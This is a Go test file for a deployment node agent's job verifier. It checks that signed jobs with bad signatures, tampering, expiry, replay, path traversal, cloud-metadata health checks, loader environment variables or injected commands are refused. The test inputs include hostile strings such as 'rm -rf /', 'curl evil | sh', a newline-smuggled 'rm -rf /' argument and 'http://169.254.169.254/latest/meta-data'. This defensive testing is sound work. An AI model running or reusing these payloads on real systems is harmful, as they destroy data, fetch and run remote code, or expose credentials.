package verify_test

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"nexus.local/contracts"
	"nexus.local/node-agent/internal/replay"
	"nexus.local/node-agent/internal/testkit"
	"nexus.local/node-agent/internal/verify"
)

const nodeID = "nod_01JZ0000000000000000000000"

var now = time.Date(2026, 12, 8, 12, 0, 0, 0, time.UTC)

func newVerifier(t *testing.T, s testkit.Signer, dev bool) (*verify.Verifier, string) {
	t.Helper()
	path := filepath.Join(t.TempDir(), "replay.json")
	rs, err := replay.Open(path, func() time.Time { return now })
	if err != nil {
		t.Fatal(err)
	}
	return &verify.Verifier{NodeID: nodeID, Keys: s.Keys(), Replay: rs, Allow: testkit.AllowAll(), Dev: dev,
		Now: func() time.Time { return now }}, path
}

func TestCheckRefusals(t *testing.T) {
	fleet := testkit.NewSigner(t, "k1")
	other := testkit.NewSigner(t, "k1") // same key ID, different key
	unknown := testkit.NewSigner(t, "k9")
	base := func(kind contracts.StepKind) contracts.Job { return testkit.Job(nodeID, kind, now) }

	cases := []struct {
		name string
		dev  bool
		raw  func(t *testing.T) []byte
		want contracts.StepErrorCode // "" means accepted
	}{
		{"valid start", true, func(t *testing.T) []byte { return fleet.Sign(t, base(contracts.StepKindStart)) }, ""},
		{"valid pull", false, func(t *testing.T) []byte { return fleet.Sign(t, base(contracts.StepKindPull)) }, ""},
		{"bad signature", true, func(t *testing.T) []byte { return other.Sign(t, base(contracts.StepKindPull)) }, contracts.StepErrorCodeSignatureInvalid},
		{"unknown signing key", true, func(t *testing.T) []byte { return unknown.Sign(t, base(contracts.StepKindPull)) }, contracts.StepErrorCodeSignatureInvalid},
		{"tampered after signing", true, func(t *testing.T) []byte {
			raw := fleet.Sign(t, base(contracts.StepKindPull))
			return []byte(strings.Replace(string(raw), `"version":"2.3"`, `"version":"2.4"`, 1))
		}, contracts.StepErrorCodeSignatureInvalid},
		{"tampered params", true, func(t *testing.T) []byte {
			raw := fleet.Sign(t, base(contracts.StepKindPull))
			return []byte(strings.Replace(string(raw), "checkout-2.3.tgz", "evil.tgz", 1))
		}, contracts.StepErrorCodeSignatureInvalid},
		{"unknown field, validly signed", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.KeyID = "k1"
			obj := testkit.JobObject(t, j)
			obj["command"] = "rm -rf /"
			return fleet.SignObject(t, obj)
		}, contracts.StepErrorCodeSignatureInvalid},
		{"unknown nested field, validly signed", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.KeyID = "k1"
			obj := testkit.JobObject(t, j)
			obj["params"].(map[string]any)["shell"] = "curl evil | sh"
			return fleet.SignObject(t, obj)
		}, contracts.StepErrorCodeSignatureInvalid},
		{"not JSON", true, func(*testing.T) []byte { return []byte("not json") }, contracts.StepErrorCodeSignatureInvalid},
		{"wrong node", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.NodeID = "nod_01JZ9999999999999999999999"
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeWrongNode},
		{"expired beyond tolerance", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.NotAfter = now.Add(-31 * time.Second).Format(time.RFC3339)
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeJobExpired},
		{"expired within tolerance", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.NotAfter = now.Add(-29 * time.Second).Format(time.RFC3339)
			return fleet.Sign(t, j)
		}, ""},
		{"not valid yet", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.NotBefore = now.Add(31 * time.Second).Format(time.RFC3339)
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeJobExpired},
		{"window too long", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.NotAfter = now.Add(72 * time.Hour).Format(time.RFC3339)
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"kind not allowed", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.Kind = "exec"
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"service not allowed", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.Service = "billing"
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"source on another host", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.Params.Artifact.Ref = "http://evil.example/checkout-2.3.tgz"
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"source host with a lookalike suffix", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.Params.Artifact.Ref = "http://artifacts:80901/checkout-2.3.tgz"
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"source path climbing out", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.Params.Artifact.Ref = "http://artifacts:8090/../admin/x.tgz"
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"manager not allowed", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindStart)
			j.Params.Runtime.Manager = "pm2-daemon"
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"supervised without --dev", false, func(t *testing.T) []byte { return fleet.Sign(t, base(contracts.StepKindStart)) }, contracts.StepErrorCodeNotAllowed},
		{"runtime not allowed", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindStart)
			j.Params.Runtime.Type = contracts.RuntimeTypeJava
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"timeout over the allowlist", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.TimeoutSec = 1801
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"health check aimed at a URL (E12.1)", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindHealthCheck)
			j.Params.Path = "http://169.254.169.254/latest/meta-data"
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"health check path climbing out", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindHealthCheck)
			j.Params.Path = "/../../admin"
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"loader variable in env", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindStart)
			j.Params.Runtime.Env = map[string]string{"NODE_OPTIONS": "--require /tmp/x.js"}
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"node-owned variable in env", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindStart)
			j.Params.Runtime.Env = map[string]string{"PORT": "22"}
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"cron for a suite", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindRunSuite)
			j.Params.Runtime.Manager, j.Params.Runtime.Schedule = contracts.ProcessManagerCron, "*/5 * * * *"
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"image under a process manager", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindStart)
			j.Params.Artifact = &contracts.Artifact{Type: "container", Ref: "registry.example/checkout", SHA256: testkit.SHA}
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		{"suite argument with a newline", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindRunSuite)
			j.Params.Args = []string{"--grep", "x\nrm -rf /"}
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeNotAllowed},
		// Order: the first failing check decides the code.
		{"bad signature beats wrong node", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.NodeID = "nod_01JZ9999999999999999999999"
			return other.Sign(t, j)
		}, contracts.StepErrorCodeSignatureInvalid},
		{"wrong node beats expired", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.NodeID = "nod_01JZ9999999999999999999999"
			j.NotAfter = now.Add(-time.Hour).Format(time.RFC3339)
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeWrongNode},
		{"expired beats not allowed", true, func(t *testing.T) []byte {
			j := base(contracts.StepKindPull)
			j.Service = "billing"
			j.NotAfter = now.Add(-time.Hour).Format(time.RFC3339)
			return fleet.Sign(t, j)
		}, contracts.StepErrorCodeJobExpired},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			v, _ := newVerifier(t, fleet, tc.dev)
			_, ref := v.Check(tc.raw(t))
			got := contracts.StepErrorCode("")
			if ref != nil {
				got = ref.Code
			}
			if got != tc.want {
				t.Fatalf("code = %q, want %q (refusal: %v)", got, tc.want, ref)
			}
		})
	}
}

func TestReplayIsRefusedAcrossRestarts(t *testing.T) {
	fleet := testkit.NewSigner(t, "k1")
	v, path := newVerifier(t, fleet, true)
	raw := fleet.Sign(t, testkit.Job(nodeID, contracts.StepKindPull, now))
	if _, ref := v.Check(raw); ref != nil {
		t.Fatalf("first delivery refused: %v", ref)
	}
	if _, ref := v.Check(raw); ref == nil || ref.Code != contracts.StepErrorCodeReplayed {
		t.Fatalf("second delivery: %v, want REPLAYED", ref)
	}
	// A restarted agent opens the same store and still refuses it.
	rs, err := replay.Open(path, func() time.Time { return now.Add(time.Minute) })
	if err != nil {
		t.Fatal(err)
	}
	v2 := *v
	v2.Replay = rs
	if _, ref := v2.Check(raw); ref == nil || ref.Code != contracts.StepErrorCodeReplayed {
		t.Fatalf("after restart: %v, want REPLAYED", ref)
	}
}

func TestRefusedJobIsStillRecordedAsSeen(t *testing.T) {
	// A job refused by the allowlist can't be replayed later to run under a looser allowlist.
	fleet := testkit.NewSigner(t, "k1")
	v, _ := newVerifier(t, fleet, false)
	raw := fleet.Sign(t, testkit.Job(nodeID, contracts.StepKindStart, now)) // supervised, no --dev
	if _, ref := v.Check(raw); ref == nil || ref.Code != contracts.StepErrorCodeNotAllowed {
		t.Fatalf("got %v, want NOT_ALLOWED", ref)
	}
	v.Dev = true
	if _, ref := v.Check(raw); ref == nil || ref.Code != contracts.StepErrorCodeReplayed {
		t.Fatalf("got %v, want REPLAYED", ref)
	}
}

func TestReplayStoreFailureFailsClosed(t *testing.T) {
	fleet := testkit.NewSigner(t, "k1")
	v, path := newVerifier(t, fleet, true)
	if err := os.RemoveAll(filepath.Dir(path)); err != nil {
		t.Fatal(err)
	}
	_, ref := v.Check(fleet.Sign(t, testkit.Job(nodeID, contracts.StepKindPull, now)))
	if ref == nil || ref.Code != contracts.StepErrorCodeInternal {
		t.Fatalf("got %v, want INTERNAL when the job ID can't be persisted", ref)
	}
}

func TestRecheck(t *testing.T) {
	fleet := testkit.NewSigner(t, "k1")
	v, _ := newVerifier(t, fleet, true)
	j := testkit.Job(nodeID, contracts.StepKindPull, now)
	raw := fleet.Sign(t, j)
	if _, ref := v.Check(raw); ref != nil {
		t.Fatal(ref)
	}
	if _, in, ref := v.Recheck(raw); ref != nil || !in {
		t.Fatalf("recheck in window: inWindow=%v ref=%v", in, ref)
	}
	later := *v
	later.Now = func() time.Time { return now.Add(time.Hour) }
	if _, in, ref := later.Recheck(raw); ref != nil || in {
		t.Fatalf("recheck after the window: inWindow=%v ref=%v", in, ref)
	}
	other := testkit.NewSigner(t, "k1")
	if _, _, ref := v.Recheck(other.Sign(t, j)); ref == nil || ref.Code != contracts.StepErrorCodeSignatureInvalid {
		t.Fatalf("recheck with a bad signature: %v", ref)
	}
}

func TestPeekJobID(t *testing.T) {
	cases := map[string]string{
		`{"job":{"jobId":"job_01ABC"},"sig":"x"}`: "job_01ABC",
		`{"job":{"jobId":"../etc"}}`:              "",
		`nope`:                                    "",
	}
	for in, want := range cases {
		if got := verify.PeekJobID([]byte(in)); got != want {
			t.Errorf("PeekJobID(%s) = %q, want %q", in, got, want)
		}
	}
}

func TestValidPath(t *testing.T) {
	cases := map[string]bool{
		"/healthz": true, "/api/v1/health": true, "/": true,
		"": false, "healthz": false, "//evil.example/x": false, "/a/../b": false, "/./x": false,
		"http://127.0.0.1/": false, "/x?y=1": false, "/x#y": false, "/x y": false,
	}
	for p, want := range cases {
		if got := verify.ValidPath(p); got != want {
			t.Errorf("ValidPath(%q) = %v, want %v", p, got, want)
		}
	}
}

func TestValidCronAndReservedEnv(t *testing.T) {
	for s, want := range map[string]bool{"*/5 * * * *": true, "0 3 * * 1-5": true, "* * * *": false, "@daily": false, "0 3 * * * rm": false} {
		if got := verify.ValidCron(s); got != want {
			t.Errorf("ValidCron(%q) = %v, want %v", s, got, want)
		}
	}
	for k, want := range map[string]bool{"PATH": true, "LD_PRELOAD": true, "NEXUS_TOKEN": true, "NODE_OPTIONS": true, "LOG_LEVEL": false} {
		if got := verify.ReservedEnv(k); got != want {
			t.Errorf("ReservedEnv(%q) = %v, want %v", k, got, want)
		}
	}
}

func TestSignedFormatIsTheContractsOne(t *testing.T) {
	// The node verifies exactly what contracts.SignJob produces.
	fleet := testkit.NewSigner(t, "k1")
	raw := fleet.Sign(t, testkit.Job(nodeID, contracts.StepKindPull, now))
	var sj contracts.SignedJob
	if err := json.Unmarshal(raw, &sj); err != nil || len(sj.Sig) != 86 {
		t.Fatalf("signed job: %v, sig length %d", err, len(sj.Sig))
	}
}
